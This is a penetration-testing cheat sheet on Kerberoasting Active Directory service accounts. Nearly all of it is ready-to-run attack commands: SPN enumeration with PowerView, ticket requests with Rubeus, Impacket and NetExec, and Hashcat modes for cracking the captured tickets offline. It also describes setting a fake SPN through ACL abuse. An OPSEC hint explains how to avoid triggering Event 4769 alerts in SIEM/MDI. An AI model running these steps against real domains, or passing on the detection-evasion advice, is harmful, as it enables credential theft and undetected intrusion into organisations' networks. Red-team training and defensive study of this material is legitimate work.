# Kerberoasting

Request Kerberos service tickets (TGS) for user accounts that have a `ServicePrincipalName` (SPN) set, then crack the service-key-encrypted ticket offline.

---

## Prerequisites
- Any valid domain user account (or Kerberos TGT).
- Target user account with `servicePrincipalName` populated (not computer accounts ending in `$`, which have random 120-char passwords).

---

## 1. Enumerate & Request TGS

{% tabs %}
{% tab title="Windows (Rubeus / PowerView)" %}
```powershell
# Enumerate SPNs
Get-DomainUser -SPN | Select-Object samaccountname, serviceprincipalname
```
```cmd
# Stats check (see encryption types: RC4 vs AES)
Rubeus.exe kerberoast /stats

# Roast all RC4-compatible or specific user (OPSEC: /rc4opsec skips AES-only accounts)
Rubeus.exe kerberoast /rc4opsec /outfile:C:\AD\Tools\loot\kerberoast.txt
Rubeus.exe kerberoast /user:<TARGET_USER> /outfile:C:\AD\Tools\loot\kerberoast.txt
```
{% endtab %}
{% tab title="Linux (Impacket / NetExec)" %}
```bash
# List SPNs without requesting tickets
impacket-GetUserSPNs <DOMAIN>/<USER>:'<PASSWORD>' -dc-ip <DC_IP>

# Request TGS and save in Hashcat format
impacket-GetUserSPNs <DOMAIN>/<USER>:'<PASSWORD>' -dc-ip <DC_IP> -request -outputfile kerberoast.txt

# NetExec LDAP Kerberoast
nxc ldap <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> --kerberoast kerberoast.txt
```
{% endtab %}
{% endtabs %}

---

## 2. Targeted Kerberoasting (via ACL Abuse)

If you hold `GenericAll`, `GenericWrite`, or `WriteProperty` (`servicePrincipalName`) on a user without an SPN, temporarily set a fake SPN, roast it, and remove it. See [Object & ACL Abuse Chains](../acl-and-gpo/object-abuse.md).

---

## 3. Offline Cracking (Hashcat)

```bash
# RC4-HMAC ($krb5tgs$23$)
hashcat -m 13100 kerberoast.txt wordlist.txt -r /usr/share/hashcat/rules/best64.rule

# AES-256 ($krb5tgs$18$)
hashcat -m 19700 kerberoast.txt wordlist.txt
```

{% hint style="warning" %}
**OPSEC & Detection:** Requesting TGS tickets for *all* SPNs at once with RC4 downgrade triggers **Event ID `4769`** (`Ticket Encryption Type: 0x17`) alerts in SIEM/MDI. Prefer `/rc4opsec` or targeting high-value accounts individually.
{% endhint %}

